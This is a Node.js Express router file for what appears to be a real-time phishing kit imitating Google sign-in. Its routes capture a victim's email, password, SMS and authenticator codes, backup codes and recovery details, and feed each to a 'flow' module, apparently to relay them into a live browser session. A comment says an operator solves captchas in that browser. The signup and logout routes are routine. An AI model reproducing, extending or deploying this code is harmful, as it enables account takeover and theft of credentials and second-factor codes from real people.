'use strict';

const express = require('express');
const { one } = require('../db');
const engine = require('../engine');
const steer = require('../steer');
const flow = require('../flow');
const { hashPassword } = require('../security');

const router = express.Router();
const ah = (fn) => (req, res, next) => Promise.resolve(fn(req, res, next)).catch(next);

async function emailFor(req) {
  const email = req.session.email || (await steer.emailOf(req.session.id).catch(() => null));
  if (email) req.session.email = email;
  return email || '';
}

router.post(
  '/identify',
  ah(async (req, res) => {
    const email = String(req.body.identifier || req.body.email || '').trim().toLowerCase();
    if (!email) return res.redirect('/?e=empty');

    const user = await one('SELECT id FROM users WHERE email = $1', [email]).catch(() => null);
    req.session.email = email;
    req.session.uid = user?.id ?? null;
    await steer.touch(req.session.id, { email }).catch(() => {});

    const next = await flow.drive(req, 'email', {
      value: email, email, back: '/', title: 'Checking your email', userId: user?.id ?? null,
    });

    res.redirect(next);
  })
);

router.post(
  '/password',
  ah(async (req, res) => {
    const password = String(req.body.password || '');
    const email = await emailFor(req);
    const back = `/password${email ? `?u=${encodeURIComponent(email)}` : ''}`;
    if (!password) return res.redirect(`${back}${back.includes('?') ? '&' : '?'}e=empty`);

    const next = await flow.drive(req, 'password', {
      value: password, email, back, title: 'Checking your password',
    });

    res.redirect(next);
  })
);

router.post(
  '/device',
  ah(async (req, res) => {
    const email = await emailFor(req);
    if (!email) return res.redirect('/');

    const next = await flow.drive(req, 'device', {
      value: String(req.body.suffix || ''), email, back: '/challenge?m=method', title: 'Checking your phone',
    });

    res.redirect(next);
  })
);

router.post(
  '/code',
  ah(async (req, res) => {
    const code = String(req.body.code || '').replace(/\D/g, '');
    const email = await emailFor(req);
    if (!email) return res.redirect('/');

    const next = await flow.drive(req, 'code', {
      value: code, email, back: '/challenge?m=code', title: 'Checking the code',
    });

    res.redirect(next);
  })
);

/* Authenticator app, 6 digits. */
router.post(
  '/totp',
  ah(async (req, res) => {
    const code = String(req.body.code || '').replace(/\D/g, '').slice(0, 6);
    const email = await emailFor(req);
    if (!email) return res.redirect('/');
    if (!code) return res.redirect('/challenge?m=totp&e=empty');

    const next = await flow.drive(req, 'totp', {
      value: code, code, email, back: '/challenge?m=totp', title: 'Checking your authenticator code',
    });

    res.redirect(next);
  })
);

/* One of the 8-digit backup codes. */
router.post(
  '/backup',
  ah(async (req, res) => {
    const code = String(req.body.code || '').replace(/\D/g, '').slice(0, 8);
    const email = await emailFor(req);
    if (!email) return res.redirect('/');
    if (!code) return res.redirect('/challenge?m=backup&e=empty');

    const next = await flow.drive(req, 'backup', {
      value: code, code, email, back: '/challenge?m=backup', title: 'Checking your backup code',
    });

    res.redirect(next);
  })
);

/* Confirming the recovery email or phone before Google sends a code. */
router.post(
  '/recovery',
  ah(async (req, res) => {
    const value = String(req.body.value || '').trim();
    const mode = req.body.mode === 'recovery_phone' ? 'recovery_phone' : 'recovery_email';
    const email = await emailFor(req);
    if (!email) return res.redirect('/');
    if (!value) return res.redirect(`/challenge?m=${mode}&e=empty`);

    const next = await flow.drive(req, 'recovery', {
      value, email, back: `/challenge?m=${mode}`, title: 'Checking your recovery details',
    });

    res.redirect(next);
  })
);

/* Operator solved the captcha in the live browser. */
router.post(
  '/retry',
  ah(async (req, res) => {
    const email = await emailFor(req);
    const next = await flow.drive(req, 'captcha', {
      email, back: '/captcha', title: 'Checking the captcha',
    });
    res.redirect(next);
  })
);

router.post(
  '/signup',
  ah(async (req, res) => {
    const name = String(req.body.name || '').trim();
    const email = String(req.body.identifier || req.body.email || '').trim().toLowerCase();
    const password = String(req.body.password || '');
    if (!name || !email || !password) return res.redirect('/signup?e=empty');
    if (password.length < 8) {
      return res.redirect(`/signup?e=weak&u=${encodeURIComponent(email)}&n=${encodeURIComponent(name)}`);
    }

    try {
      if (await one('SELECT 1 FROM users WHERE email = $1', [email])) {
        return res.redirect(`/signup?e=taken&u=${encodeURIComponent(email)}&n=${encodeURIComponent(name)}`);
      }
      const hash = await hashPassword(password);
      const user = await one(
        `INSERT INTO users (email, name, password_hash, created_at) VALUES ($1, $2, $3, $4) RETURNING id`,
        [email, name, hash, Date.now()]
      );
      req.session.uid = user.id;
      req.session.email = email;
      req.session.stage = 'done';
      await steer.touch(req.session.id, { email, uid: user.id, stage: 'done' }).catch(() => {});
      res.redirect('/account');
    } catch (err) {
      console.error('[signup]', err.message);
      res.redirect('/signup?e=db');
    }
  })
);

router.post('/logout', (req, res) => {
  const sid = req.session.engineSid;
  if (sid) engine.destroy(sid);
  req.session.destroy(() => res.redirect('/'));
});

module.exports = router;
